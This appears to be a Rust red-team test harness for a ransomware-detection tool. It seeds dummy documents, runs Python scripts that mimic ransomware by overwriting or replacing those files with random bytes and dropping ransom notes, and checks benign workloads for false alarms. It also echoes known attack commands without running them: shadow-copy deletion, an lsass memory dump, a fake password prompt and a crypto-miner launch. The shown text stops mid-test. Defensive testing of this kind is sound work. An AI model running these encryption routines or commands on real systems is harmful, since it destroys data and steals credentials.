//! 有毒环境评测 / Red-team evaluation harness
//!
//! 在真实系统上运行一组**无害但行为真实**的攻击模拟与正常负载，按生产方式启动
//! 文件监控（Windows 另接 ETW）与采集检测线程，逐项记录：是否检出、检出耗时、
//! 损失文件数、处置结果、是否误报，输出 Markdown / JSON 报告（CI 写入运行摘要页）。
//!
//! 不使用任何真实恶意样本：勒索行为由 Python 脚本模拟（只处理本评测创建的文件），
//! 查杀用 EICAR 标准测试文件，前兆用「只携带特征、不执行破坏」的命令行。
//!
//! 判定原则：未检出如实记录、不使 CI 失败；**误报**（正常负载被判勒索 / 被处置）与
//! **误处置**（处置了不是攻击者的进程）是回归，使 CI 失败。
//!
//! 运行：`cargo test --test redteam_eval -- --ignored --nocapture`

#![cfg(any(target_os = "macos", target_os = "windows"))]

use std::path::{Path, PathBuf};
use std::process::{Child, Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use ransom_guard::domain::{Severity};
use ransom_guard::engine::state::Shared;

#[cfg(target_os = "windows")]
const PYTHON: &str = "python";
#[cfg(target_os = "macos")]
const PYTHON: &str = "/usr/bin/python3";

fn base_dir() -> PathBuf {
    if let Ok(d) = std::env::var("RG_EVAL_DIR") {
        return PathBuf::from(d);
    }
    // Windows 避开 AppData\Local\Temp（被监控规则忽略的系统临时目录）
    if cfg!(target_os = "windows") {
        PathBuf::from(r"C:\rg-eval")
    } else {
        std::env::temp_dir().join(format!("rg-test-eval-{}", std::process::id()))
    }
}

// ---------------------------------------------------------------- 攻击 / 负载脚本

/// 公共片段：收集指定后缀的文件
const PY_COLLECT: &str = r#"
import os, sys, time
root = sys.argv[1]
def collect(ext):
    out = []
    for d, _, names in os.walk(root):
        for n in names:
            if n.endswith(ext) and not n.startswith('.'):
                out.append(os.path.join(d, n))
    out.sort()
    return out
"#;

/// 异地加密：写出 X.ext 后删除原文件，每 10 个文件投放一封勒索信
const PY_OUT_OF_PLACE: &str = r#"
for i, f in enumerate(collect('.docx')):
    data = open(f, 'rb').read()
    with open(f + '.qz7k', 'wb') as o:
        o.write(os.urandom(len(data))); o.flush(); os.fsync(o.fileno())
    os.remove(f)
    if i % 10 == 0:
        open(os.path.join(os.path.dirname(f), 'HOW_TO_DECRYPT.txt'), 'w').write(
            'All your files are encrypted. To decrypt pay bitcoin. Contact via Tor: abc.onion')
    time.sleep(0.08)
time.sleep(60)
"#;

/// 原地加密：覆盖全部内容后改名
const PY_IN_PLACE: &str = r#"
for f in collect('.xlsx'):
    n = os.path.getsize(f)
    with open(f, 'r+b') as h:
        h.write(os.urandom(n)); h.flush(); os.fsync(h.fileno())
    os.rename(f, f + '.crypt')
    time.sleep(0.08)
time.sleep(60)
"#;

/// 间歇加密：只加密文件头 4KB（LockBit 3.0 / BlackCat 提速手法）
const PY_INTERMITTENT: &str = r#"
for f in collect('.csv'):
    with open(f, 'r+b') as h:
        h.write(os.urandom(4096)); h.flush(); os.fsync(h.fileno())
    os.rename(f, f + '.lb3x')
    time.sleep(0.08)
time.sleep(60)
"#;

/// 慢速加密：每 1.5 秒一个文件，试图低于批量阈值
const PY_SLOW: &str = r#"
for f in collect('.pdf'):
    data = open(f, 'rb').read()
    with open(f, 'wb') as h:
        h.write(os.urandom(len(data))); h.flush(); os.fsync(h.fileno())
    os.rename(f, f + '.slow')
    time.sleep(1.5)
time.sleep(60)
"#;

/// 多进程并行加密：3 个 worker 分摊文件
const PY_PARALLEL: &str = r#"
import multiprocessing
def work(files):
    for f in files:
        data = open(f, 'rb').read()
        with open(f + '.mpx', 'wb') as o:
            o.write(os.urandom(len(data))); o.flush(); os.fsync(o.fileno())
        os.remove(f)
        time.sleep(0.05)
    time.sleep(60)
if __name__ == '__main__':
    files = collect('.pptx')
    ps = [multiprocessing.Process(target=work, args=(files[i::3],)) for i in range(3)]
    for p in ps: p.start()
    time.sleep(60)
"#;

/// 只投放勒索信（不加密）：应告警，但证据不足以判定勒索
const PY_NOTES_ONLY: &str = r#"
for d, subs, _ in list(os.walk(root)):
    open(os.path.join(d, 'README_RESTORE_FILES.txt'), 'w').write(
        'Your files are encrypted! To decrypt them pay bitcoin. Contact us via Tor .onion, private key will be deleted')
    time.sleep(0.05)
time.sleep(20)
"#;

/// 正常负载：压缩后删除原文件、复制目录、批量写日志、批量导出图片
const PY_BENIGN_ARCHIVE: &str = r#"
import zipfile, shutil
for f in collect('.docx'):
    with zipfile.ZipFile(f + '.zip', 'w', zipfile.ZIP_DEFLATED) as z:
        z.write(f, os.path.basename(f))
    os.remove(f)
time.sleep(2)
"#;
const PY_BENIGN_COPY_LOGS: &str = r#"
import shutil
srcs = [os.path.join(root, d) for d in os.listdir(root) if os.path.isdir(os.path.join(root, d))]
for i, s in enumerate(srcs):
    shutil.copytree(s, s + '-backup')
logs = os.path.join(root, 'logs'); os.makedirs(logs, exist_ok=True)
for i in range(300):
    open(os.path.join(logs, 'app-%03d.log' % i), 'w').write(('2026-12-23 INFO request ok id=%d\n' % i) * 40)
time.sleep(2)
"#;
const PY_BENIGN_PHOTOS: &str = r#"
# 批量导出照片：JPEG 文件头正确、内容高熵（压缩数据），新文件名
out = os.path.join(root, 'export'); os.makedirs(out, exist_ok=True)
for i in range(200):
    with open(os.path.join(out, 'IMG_%04d.jpg' % i), 'wb') as h:
        h.write(b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00')
        h.write(os.urandom(64 * 1024))
        h.write(b'\xff\xd9')
time.sleep(2)
"#;

const EICAR: &str = r"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

// ---------------------------------------------------------------- 数据准备

fn seed_files(dir: &Path, ext: &str, n: usize, subdirs: usize) -> Vec<PathBuf> {
    let mut out = Vec::new();
    for d in 0..subdirs {
        let sub = dir.join(format!("dept{d}"));
        std::fs::create_dir_all(&sub).unwrap();
        for i in 0..n / subdirs {
            let p = sub.join(format!("file{i}.{ext}"));
            let data = match ext {
                "csv" | "txt" => {
                    let mut t = String::new();
                    let mut k = i as u32;
                    while t.len() < 64 * 1024 {
                        t.push_str(&format!("{k},2026-12-23,客户{},{}.{:02},已支付\n", k % 997, k % 5000, k % 100));
                        k += 1;
                    }
                    t.into_bytes()
                }
                "pdf" => {
                    let mut v = b"%PDF-1.7\n".to_vec();
                    v.extend((0..128 * 1024u32).map(|x| b'a' + (x % 23) as u8));
                    v
                }
                _ => {
                    // Office（ZIP 容器）：PK 头 + 可压缩内容
                    let mut v = b"PK\x03\x04".to_vec();
                    v.extend((0..128 * 1024u32).map(|x| (x % 251) as u8));
                    v
                }
            };
            std::fs::write(&p, data).unwrap();
            out.push(p);
        }
    }
    out
}

fn intact(files: &[PathBuf], originals: &[Vec<u8>]) -> usize {
    files
        .iter()
        .zip(originals)
        .filter(|(p, o)| std::fs::read(p).map(|b| &b == *o).unwrap_or(false))
        .count()
}

// ---------------------------------------------------------------- 运行环境

struct Env {
    shared: Arc<Mutex<Shared>>,
    base: PathBuf,
}

/// 模拟脚本放在评测目录旁边（不在被监控目录里，免得脚本本身被当作样本）
fn scripts_dir(base: &std::path::Path) -> PathBuf {
    base.with_file_name(format!("{}-scripts", base.file_name().unwrap().to_string_lossy()))
}

fn start_env() -> Env {
    let base = base_dir();
    let _ = std::fs::remove_dir_all(&base);
    std::fs::create_dir_all(&base).unwrap();
    // 审计日志、取证、隔离区等数据目录全部放到评测目录，不污染本机真实数据
    let data = std::env::temp_dir().join(format!("rg-test-eval-data-{}", std::process::id()));
    std::env::set_var("RANSOM_GUARD_CONFIG_DIR", &data);
    std::env::set_var("RANSOM_GUARD_QUARANTINE_DIR", data.join("quarantine"));
    let shared = Arc::new(Mutex::new(Shared::new(true)));
    {
        let mut s = shared.lock().unwrap();
        s.settings.demo = false;
        s.settings.realtime_scan = true;
        s.settings.auto_quarantine = true;
        s.settings.shield_enabled = true;
        s.settings.auto_suspend = true;
        s.settings.auto_kill = false;
        s.settings.auto_rollback = true;
        s.settings.auto_forensics = false;
        s.settings.notify_enabled = false;
        s.settings.watch_dirs = vec![base.display().to_string()];
    }
    #[cfg(target_os = "windows")]
    match ransom_guard::engine::sensors::etw::start(&shared) {
        Ok(m) => println!("{m}"),
        Err(e) => println!("ETW 启动失败: {e}"),
    }
    ransom_guard::engine::sensors::watch::start(shared.clone());
    // 与生产一致的采集 + 检测循环（进程命令行规则、前兆、持久化）
    {
        let s2 = shared.clone();
        std::thread::spawn(move || loop {
            let settings = s2.lock().unwrap().settings.clone();
            if let Ok(mut snap) = ransom_guard::engine::sensors::collect::collect_snapshot(&settings) {
                // 只评估评测自己派生的进程：本机运行时绝不能处置用户的真实进程
                // （例如命令行里恰好带着「vssadmin delete shadows」字样的编辑器 / 终端）
                let me = std::process::id();
                let ours: std::collections::HashSet<u32> = std::iter::once(me)
                    .chain(ransom_guard::engine::detect::attribution::descendants(
                        &ransom_guard::engine::detect::attribution::list_procs(),
                        me,
                        4096,
                    ))
                    .collect();
                snap.procs.retain(|p| ours.contains(&p.process_id));
                ransom_guard::engine::detect::evaluate(&s2, &snap);
            }
            std::thread::sleep(Duration::from_secs(2));
        });
    }
    // 预热：归因器建立平时写入基线
    std::thread::sleep(Duration::from_secs(8));
    Env { shared, base }
}

fn latest_id(env: &Env) -> u64 {
    env.shared.lock().unwrap().alerts.first().map(|a| a.id).unwrap_or(0)
}

#[derive(Clone, Debug)]
struct Found {
    severity: Severity,
    title: String,
    pid: Option<u32>,
    action: String,
    attack: Vec<String>,
    detail: String,
}

/// 收集 `since` 之后的告警
fn alerts_since(env: &Env, since: u64) -> Vec<Found> {
    env.shared
        .lock()
        .unwrap()
        .alerts
        .iter()
        .take_while(|a| a.id > since)
        .map(|a| Found {
            severity: a.severity,
            title: a.title.clone(),
            pid: a.pid,
            action: a.auto_action.clone(),
            attack: a.attack.clone(),
            detail: a.detail.clone(),
        })
        .collect()
}

/// 未检出诊断：窗口内的告警，以及最近几条告警（判定可能被去重吞掉）
fn print_miss(env: &Env, since: u64) {
    println!("--- 行为引擎: {}", ransom_guard::engine::sensors::watch::behavior_feed::debug_snapshot());
    for a in alerts_since(env, since) {
        println!("--- 窗口内告警: [{:?}] {} | {}", a.severity, a.title, a.detail.chars().take(300).collect::<String>());
    }
    for a in env.shared.lock().unwrap().alerts.iter().take(4) {
        println!("--- 最近告警 #{}: {} | {}", a.id, a.title, a.detail.chars().take(400).collect::<String>());
    }
}

fn spawn_py(env: &Env, dir: &Path, body: &str) -> Child {
    // 模拟脚本放在受监控目录之外：脚本源码含勒索信文本，写进受监控目录会被当成投放勒索信，
    // 让场景之间互相干扰
    let scripts = scripts_dir(&env.base);
    std::fs::create_dir_all(&scripts).unwrap();
    let script = scripts.join(format!("sim-{}.py", dir.file_name().unwrap().to_string_lossy()));
    std::fs::write(&script, format!("{PY_COLLECT}\n{body}")).unwrap();
    Command::new(PYTHON)
        .arg(&script)
        .arg(dir)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("启动 python")
}

/// 进程及其子孙（用于判定处置是否命中攻击者）
fn family_of(root: u32) -> Vec<u32> {
    let table = ransom_guard::engine::detect::attribution::list_procs();
    let mut out = vec![root];
    out.extend(ransom_guard::engine::detect::attribution::descendants(&table, root, 64));
    out
}

fn kill_tree(child: &mut Child, family: &[u32]) {
    for pid in family.iter().rev() {
        #[cfg(target_os = "windows")]
        let _ = Command::new("taskkill").args(["/F", "/PID", &pid.to_string()]).output();
        #[cfg(target_os = "macos")]
        let _ = Command::new("/bin/kill").args(["-9", &pid.to_string()]).output();
    }
    let _ = child.kill();
    let _ = child.wait();
}

// ---------------------------------------------------------------- 结果

#[derive(Clone, Debug, PartialEq)]
enum Expect {
    /// 应判定勒索并处置
    Contain,
    /// 应产生告警（不要求处置）
    Alert,
    /// 正常负载：不得判定勒索、不得处置
    Benign,
}

#[derive(Clone, Debug)]
struct Row {
    name: &'static str,
    category: &'static str,
    expect: Expect,
    detected: bool,
    seconds: Option<f64>,
    lost: Option<(usize, usize)>,
    action: String,
    verdict: &'static str,
    regression: bool,
    note: String,
}

impl Row {
    fn new(name: &'static str, category: &'static str, expect: Expect) -> Self {
        Self {
            name,
            category,
            expect,
            detected: false,
            seconds: None,
            lost: None,
            action: String::new(),
            verdict: "",
            regression: false,
            note: String::new(),
        }
    }
}

/// 运行一个勒索模拟：等待带处置的严重告警，统计耗时与损失
fn attack(
    env: &Env,
    row: &mut Row,
    sub: &str,
    ext: &str,
    files: usize,
    body: &str,
    timeout: Duration,
) {
    let dir = env.base.join(sub);
    let paths = seed_files(&dir, ext, files, 3);
    let originals: Vec<Vec<u8>> = paths.iter().map(|p| std::fs::read(p).unwrap()).collect();
    // 真实环境里文档早在攻击前就存在：等文件写完静默、被克隆为还原点后再发起攻击
    std::thread::sleep(Duration::from_millis(3500));
    let since = latest_id(env);
    let log_from = env.shared.lock().unwrap().auto_log.len();
    let t0 = Instant::now();
    let mut child = spawn_py(env, &dir, body);
    let root = child.id();
    let mut hit: Option<Found> = None;
    while t0.elapsed() < timeout {
        std::thread::sleep(Duration::from_millis(250));
        if let Some(a) = alerts_since(env, since)
            .into_iter()
            .find(|a| a.title.contains("行为引擎") && a.severity == Severity::Critical && !a.action.is_empty())
        {
            hit = Some(a);
            break;
        }
    }
    let seconds = t0.elapsed().as_secs_f64();
    let family = family_of(root);
    // 回滚在后台进行，给它几秒
    if hit.is_some() {
        std::thread::sleep(Duration::from_secs(4));
    }
    let ok = intact(&paths, &originals);
    let all = alerts_since(env, since);
    kill_tree(&mut child, &family);
    println!("--- {} (攻击者 {family:?})", row.name);
    for l in env.shared.lock().unwrap().auto_log.iter().skip(log_from) {
        println!("    log: {}", l.chars().take(300).collect::<String>());
    }
    for a in all.iter().rev() {
        println!("    [{:?}] pid={:?} {} | {}", a.severity, a.pid, a.title, a.action);
        if a.title.contains("行为引擎") {
            println!("        {}", a.detail.chars().take(400).collect::<String>());
        }
    }

    row.lost = Some((paths.len() - ok, paths.len()));
    match hit {
        Some(a) => {
            row.detected = true;
            row.seconds = Some(seconds);
            row.action = a.action.clone();
            let on_attacker = a.pid.is_some_and(|p| family.contains(&p));
            if !on_attacker {
                row.regression = true;
                row.verdict = "误处置";
                row.note = format!("处置了 PID {:?}，攻击者进程树为 {family:?}", a.pid);
            } else {
                row.verdict = "已拦截";
            }
        }
        None => {
            let any = all.iter().any(|a| a.title.contains("行为引擎") || a.title.contains("诱饵"));
            row.verdict = if any { "仅告警" } else { "未检出" };
            row.note = all
                .iter()
                .take(2)
                .map(|a| format!("[{:?}] {}", a.severity, a.title))
                .collect::<Vec<_>>()
                .join("；");
        }
    }
}

/// 运行一个正常负载：不得产生勒索判定或处置
fn benign(env: &Env, row: &mut Row, sub: &str, ext: &str, body: &str) {
    let dir = env.base.join(sub);
    seed_files(&dir, ext, 120, 3);
    let since = latest_id(env);
    let mut child = spawn_py(env, &dir, body);
    let t0 = Instant::now();
    let _ = child.wait();
    std::thread::sleep(Duration::from_secs(4));
    row.seconds = Some(t0.elapsed().as_secs_f64());
    let bad: Vec<Found> = alerts_since(env, since)
        .into_iter()
        .filter(|a| a.title.contains("行为引擎") && (a.severity == Severity::Critical || !a.action.is_empty()))
        .collect();
    if bad.is_empty() {
        row.verdict = "无误报";
    } else {
        row.detected = true;
        row.regression = true;
        row.verdict = "误报";
        row.action = bad[0].action.clone();
        row.note = bad[0].title.clone();
        println!("--- 误报详情 {}: {}", row.name, bad[0].detail.chars().take(600).collect::<String>());
    }
}

/// 存储方式（不压缩）的 zip：评测只验证查杀，不依赖压缩库
fn stored_zip(files: &[(&str, &[u8])]) -> Vec<u8> {
    let crc = |d: &[u8]| {
        let mut c = 0xFFFF_FFFFu32;
        for b in d {
            c ^= *b as u32;
            for _ in 0..8 {
                c = if c & 1 != 0 { (c >> 1) ^ 0xEDB8_8320 } else { c >> 1 };
            }
        }
        !c
    };
    let (mut out, mut cd) = (Vec::new(), Vec::new());
    for (name, body) in files {
        let off = out.len() as u32;
        let head = |sig: &[u8], extra: &[u8]| {
            let mut h = sig.to_vec();
            h.extend_from_slice(extra);
            h.extend_from_slice(&20u16.to_le_bytes());
            h.extend_from_slice(&0x0800u16.to_le_bytes()); // UTF-8 文件名
            h.extend_from_slice(&0u16.to_le_bytes());
            h.extend_from_slice(&[0; 4]);
            h.extend_from_slice(&crc(body).to_le_bytes());
            h.extend_from_slice(&(body.len() as u32).to_le_bytes());
            h.extend_from_slice(&(body.len() as u32).to_le_bytes());
            h.extend_from_slice(&(name.len() as u16).to_le_bytes());
            h
        };
        out.extend(head(b"PK\x03\x04", &[]));
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name.as_bytes());
        out.extend_from_slice(body);
        cd.extend(head(b"PK\x01\x02", &20u16.to_le_bytes()));
        cd.extend_from_slice(&[0; 12]);
        cd.extend_from_slice(&off.to_le_bytes());
        cd.extend_from_slice(name.as_bytes());
    }
    let cd_off = out.len() as u32;
    out.extend_from_slice(&cd);
    out.extend_from_slice(b"PK\x05\x06\0\0\0\0");
    out.extend_from_slice(&(files.len() as u16).to_le_bytes());
    out.extend_from_slice(&(files.len() as u16).to_le_bytes());
    out.extend_from_slice(&(cd.len() as u32).to_le_bytes());
    out.extend_from_slice(&cd_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

/// 带 VBA 模块的 OLE 文档：模块源码按 MS-OVBA 格式写成全字面量的压缩容器
fn ole_with_vba(src: &[u8]) -> Vec<u8> {
    let mut doc = vec![0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
    doc.resize(1024, 0);
    let mut body = Vec::new();
    for chunk in src.chunks(8) {
        body.push(0);
        body.extend_from_slice(chunk);
    }
    doc.push(0x01);
    doc.extend_from_slice(&(0xB000u16 | (body.len() as u16 - 1)).to_le_bytes());
    doc.extend_from_slice(&body);
    doc.resize(doc.len() + 512, 0);
    doc
}

/// 落地一个文件，等待查杀告警；`expect_hit=false` 时出现查杀告警即误报
fn drop_file(env: &Env, row: &mut Row, name: &str, content: &[u8], expect_hit: bool) {
    let dir = env.base.join("drops");
    std::fs::create_dir_all(&dir).unwrap();
    let path = dir.join(name);
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).unwrap();
    }
    let since = latest_id(env);
    let t0 = Instant::now();
    let written = std::fs::write(&path, content).is_ok();
    let wait = if expect_hit { Duration::from_secs(10) } else { Duration::from_secs(5) };
    let mut found = None;
    while t0.elapsed() < wait {
        std::thread::sleep(Duration::from_millis(200));
        if let Some(a) = alerts_since(env, since).into_iter().find(|a| a.title.starts_with("恶意文件")) {
            found = Some(a);
            break;
        }
    }
    std::thread::sleep(Duration::from_millis(300));
    match (found, expect_hit) {
        (Some(a), true) => {
            row.detected = true;
            row.seconds = Some(t0.elapsed().as_secs_f64());
            row.verdict = "已检出";
            row.action = alerts_since(env, since)
                .into_iter()
                .find(|x| x.title == a.title)
                .map(|x| x.action)
                .unwrap_or_default();
            row.note = a.title.clone();
        }
        (None, true) => {
            row.verdict = "未检出";
            row.note = if !written || !path.exists() { "文件被系统自带杀软拦截或移除".into() } else { String::new() };
        }
        (Some(a), false) => {
            row.detected = true;
            row.regression = true;
            row.verdict = "误报";
            row.note = a.title.clone();
        }
        (None, false) => row.verdict = "无误报",
    }
}

// ---------------------------------------------------------------- 报告

fn report(rows: &[Row]) -> String {
    let os = if cfg!(target_os = "windows") { "Windows" } else { "macOS" };
    let mut md = format!("## Ransom Guard 有毒环境评测（{os}）\n\n");
    md.push_str("| 场景 | 类别 | 期望 | 结果 | 耗时 | 损失文件 | 处置 / 说明 |\n|---|---|---|---|---|---|---|\n");
    for r in rows {
        let expect = match r.expect {
            Expect::Contain => "拦截",
            Expect::Alert => "告警",
            Expect::Benign => "不误报",
        };
        let mark = match (r.regression, r.verdict) {
            (true, _) => "❌",
            (_, "已拦截" | "无误报" | "已告警" | "已检出") => "✅",
            _ => "⚠️",
        };
        let lost = r.lost.map(|(l, t)| format!("{l}/{t}")).unwrap_or_else(|| "-".into());
        let secs = r.seconds.map(|s| format!("{s:.1}s")).unwrap_or_else(|| "-".into());
        let mut info = r.action.chars().take(90).collect::<String>();
        if !r.note.is_empty() {
            if !info.is_empty() {
                info.push_str(" · ");
            }
            info.push_str(&r.note.chars().take(140).collect::<String>());
        }
        md.push_str(&format!(
            "| {} | {} | {} | {mark} {} | {secs} | {lost} | {} |\n",
            r.name,
            r.category,
            expect,
            r.verdict,
            info.replace('|', "/")
        ));
    }
    let attacks: Vec<&Row> = rows.iter().filter(|r| r.expect != Expect::Benign).collect();
    let caught = attacks.iter().filter(|r| r.verdict == "已拦截" || r.verdict == "已告警" || r.verdict == "已检出").count();
    let fp = rows.iter().filter(|r| r.expect == Expect::Benign && r.regression).count();
    md.push_str(&format!(
        "\n**攻击场景 {}/{} 达到期望，正常负载误报 {} 个，误处置 {} 个**\n",
        caught,
        attacks.len(),
        fp,
        rows.iter().filter(|r| r.verdict == "误处置").count()
    ));
    md
}

fn json(rows: &[Row]) -> String {
    let items: Vec<String> = rows
        .iter()
        .map(|r| {
            format!(
                "{{\"name\":{:?},\"category\":{:?},\"expect\":{:?},\"verdict\":{:?},\"detected\":{},\"seconds\":{},\"lost\":{},\"total\":{},\"regression\":{}}}",
                r.name,
                r.category,
                format!("{:?}", r.expect),
                r.verdict,
                r.detected,
                r.seconds.map(|s| format!("{s:.2}")).unwrap_or_else(|| "null".into()),
                r.lost.map(|(l, _)| l.to_string()).unwrap_or_else(|| "null".into()),
                r.lost.map(|(_, t)| t.to_string()).unwrap_or_else(|| "null".into()),
                r.regression
            )
        })
        .collect();
    format!("[{}]\n", items.join(",\n"))
}

// ---------------------------------------------------------------- 评测主体

/// `RG_EVAL_ONLY=间歇,并行` 只运行名称包含任一关键字的场景（排查用）
fn want(name: &str) -> bool {
    match std::env::var("RG_EVAL_ONLY") {
        Ok(v) if !v.trim().is_empty() => v.split(',').any(|k| name.contains(k.trim())),
        _ => true,
    }
}

#[test]
#[ignore]
fn redteam_evaluation() {
    let env = start_env();
    let mut rows = Vec::new();
    let t = Duration::from_secs(45);

    if want("异地加密（写新文件后删原文件 + 勒索信）") {
    let mut r = Row::new("异地加密（写新文件后删原文件 + 勒索信）", "勒索", Expect::Contain);
    attack(&env, &mut r, "out-of-place", "docx", 120, PY_OUT_OF_PLACE, t);
    rows.push(r);
    }

    if want("原地加密（覆盖后改名）") {
    let mut r = Row::new("原地加密（覆盖后改名）", "勒索", Expect::Contain);
    attack(&env, &mut r, "in-place", "xlsx", 120, PY_IN_PLACE, t);
    rows.push(r);
    }

    if want("间歇加密（只加密文件头 4KB）") {
    let mut r = Row::new("间歇加密（只加密文件头 4KB）", "勒索", Expect::Contain);
    attack(&env, &mut r, "intermittent", "csv", 120, PY_INTERMITTENT, t);
    rows.push(r);
    }

    if want("3 进程并行加密") {
    let mut r = Row::new("3 进程并行加密", "勒索", Expect::Contain);
    // 300 个文件：120 个文件约 2 秒即加密完，远短于真实勒索的持续时间
    attack(&env, &mut r, "parallel", "pptx", 300, PY_PARALLEL, t);
    rows.push(r);
    }

    if want("慢速加密（每 1.5 秒一个文件）") {
    let mut r = Row::new("慢速加密（每 1.5 秒一个文件）", "勒索", Expect::Contain);
    attack(&env, &mut r, "slow", "pdf", 30, PY_SLOW, Duration::from_secs(60));
    rows.push(r);
    }

    // 只投放勒索信：期望至少告警
    if want("只投放勒索信（不加密）") {
        let mut r = Row::new("只投放勒索信（不加密）", "勒索", Expect::Alert);
        let dir = env.base.join("notes");
        seed_files(&dir, "txt", 30, 6);
        let since = latest_id(&env);
        let t0 = Instant::now();
        let mut child = spawn_py(&env, &dir, PY_NOTES_ONLY);
        let mut found = None;
        while t0.elapsed() < Duration::from_secs(20) {
            std::thread::sleep(Duration::from_millis(250));
            if let Some(a) = alerts_since(&env, since).into_iter().find(|a| a.title.contains("行为引擎")) {
                found = Some(a);
                break;
            }
        }
        let family = family_of(child.id());
        kill_tree(&mut child, &family);
        match found {
            Some(a) => {
                r.detected = true;
                r.seconds = Some(t0.elapsed().as_secs_f64());
                r.verdict = "已告警";
                r.note = format!("[{:?}] {}", a.severity, a.title);
                if !a.action.is_empty() && !a.pid.is_some_and(|p| family.contains(&p)) {
                    r.regression = true;
                    r.verdict = "误处置";
                }
            }
            None => {
                r.verdict = "未检出";
                print_miss(&env, since);
            }
        }
        rows.push(r);
    }

    // 前兆：命令行携带删除卷影 / 本地快照特征，但不执行破坏
    if want("删除卷影 / 本地快照命令（只带特征，不执行）") {
        let mut r = Row::new("删除卷影 / 本地快照命令（只带特征，不执行）", "前兆", Expect::Alert);
        let since = latest_id(&env);
        #[cfg(target_os = "windows")]
        let mut child = Command::new("cmd")
            .args(["/c", "echo vssadmin delete shadows /all /quiet & ping -n 12 127.0.0.1 >nul"])
            .stdout(Stdio::null())
            .spawn()
            .unwrap();
        #[cfg(target_os = "macos")]
        let mut child = Command::new("/bin/sh")
            .args(["-c", ": tmutil deletelocalsnapshots /; sleep 12"])
            .spawn()
            .unwrap();
        let t0 = Instant::now();
        let mut found = None;
        while t0.elapsed() < Duration::from_secs(12) {
            std::thread::sleep(Duration::from_millis(250));
            if let Some(a) = alerts_since(&env, since)
                .into_iter()
                .find(|a| a.attack.iter().any(|t| t.starts_with("T1490")))
            {
                found = Some(a);
                break;
            }
        }
        let family = family_of(child.id());
        kill_tree(&mut child, &family);
        match found {
            Some(a) => {
                r.detected = true;
                r.seconds = Some(t0.elapsed().as_secs_f64());
                r.verdict = "已告警";
                r.action = a.action.clone();
                r.note = format!("[{:?}] {}", a.severity, a.title);
            }
            None => {
                r.verdict = "未检出";
                print_miss(&env, since);
            }
        }
        rows.push(r);
    }

    // 前兆：凭据窃取命令，只带特征不执行（Windows 转储 lsass，macOS 伪造系统密码框）
    if want("凭据窃取命令（只带特征，不执行）") {
        let mut r = Row::new("凭据窃取命令（只带特征，不执行）", "前兆", Expect::Alert);
        let since = latest_id(&env);
        #[cfg(target_os = "windows")]
        let mut child = Command::new("cmd")
            .args(["/c", r"echo rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Users\Public\l.dmp full & ping -n 22 127.0.0.1 >nul"])
            .stdout(Stdio::null())
            .spawn()
            .unwrap();
        #[cfg(target_os = "macos")]
        let mut child = Command::new("/bin/sh")
            .args(["-c", r#": osascript -e 'display dialog "需要更新系统设置" default answer "" with hidden answer'; sleep 22"#])
            .spawn()
            .unwrap();
        let t0 = Instant::now();
        let mut found = None;
        while t0.elapsed() < Duration::from_secs(20) {
            std::thread::sleep(Duration::from_millis(250));
            if let Some(a) = alerts_since(&env, since)
                .into_iter()
                .find(|a| a.attack.iter().any(|t| t.starts_with("T1003") || t.starts_with("T1056")))
            {
                found = Some(a);
                break;
            }
        }
        let family = family_of(child.id());
        kill_tree(&mut child, &family);
        match found {
            Some(a) => {
                r.detected = true;
                r.seconds = Some(t0.elapsed().as_secs_f64());
                r.verdict = "已告警";
                r.action = a.action.clone();
                r.note = format!("[{:?}] {}", a.severity, a.title);
            }
            None => {
                r.verdict = "未检出";
                print_miss(&env, since);
            }
        }
        rows.push(r);
    }

    // 前兆：挖矿程序命令行，只带矿池地址与参数，不挖矿
    if want("挖矿命令（只带矿池参数，不挖矿）") {
        let mut r = Row::new("挖矿命令（只带矿池参数，不挖矿）", "前兆", Expect::Alert);
        let since = latest_id(&env);
        #[cfg(target_os = "windows")]
        let mut child = Command::new("cmd")
            .args(["/c", "echo xmrig -o stratum+tcp://127.0.0.1:3333 --donate-level 1 & ping -n 22 127.0.0.1 >nul"])
            .stdout(Stdio::null())
            .spawn()
            .unwrap();
        #[cfg(target_os = "macos")]
        let mut child = Command::new("/bin/sh")
            .args(["-c", ": xmrig -o stratum+tcp://127.0.0.1:3333 --donate-level 1; sleep 22"])
            .spawn()
            .unwrap();
        let t0 = Instant::now();
        let mut found = None;
        while t0.elapsed() < Duration::from_secs(20) {
            std::thread::sleep(Duration::from_millis(250));
            if let Some(a) = alerts_since(&env, since).into_iter().find(|a| a.attack.iter().any(|t| t == "T1496") && a.title.contains("挖矿")) {
                found = Some(a);
                break;
            }
        }
        let family = family_of(child.id());
        kill_tree(&mut child, &family);
        match found {
            Some(a) => {
                r.detected = true;
                r.seconds = Some(t0.elapsed().as_secs_f64());
                r.verdict = "已告警";
                r.action = a.action.clone();
                r.note = format!("[{:?}] {}", a.severity, a.title);
            }
            None => {
                r.verdict = "未检出";
                print_miss(&env, since);
            }
        }
        rows.push(r);
    }

    // 查杀：EICAR 标准测试文件落地
    if want("EICAR 测试文件落地") {
        let mut r = Row::new("EICAR 测试文件落地", "查杀", Expect::Alert);
        let dir = env.base.join("eicar");
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("eicar.com");
        let since = latest_id(&env);
        let t0 = Instant::now();
        let written = std::fs::write(&path, EICAR).is_ok();
        let mut found = None;
        while t0.elapsed() < Duration::from_secs(15) {
            std::thread::sleep(Duration::from_millis(250));
            if let Some(a) = alerts_since(&env, since)
                .into_iter()
                .find(|a| a.title.to_lowercase().contains("eicar") || a.title.contains("病毒") || a.title.contains("恶意文件"))
            {
                found = Some(a);
                break;
            }
        }
        let gone = !path.exists();
        match found {
            Some(a) => {
                // 处置结果在告警之后写入
                std::thread::sleep(Duration::from_millis(300));
                r.detected = true;
                r.seconds = Some(t0.elapsed().as_secs_f64());
                r.verdict = "已检出";
                r.action = alerts_since(&env, since)
                    .into_iter()
                    .find(|x| x.title == a.title)
                    .map(|x| x.action)
                    .unwrap_or(a.action.clone());
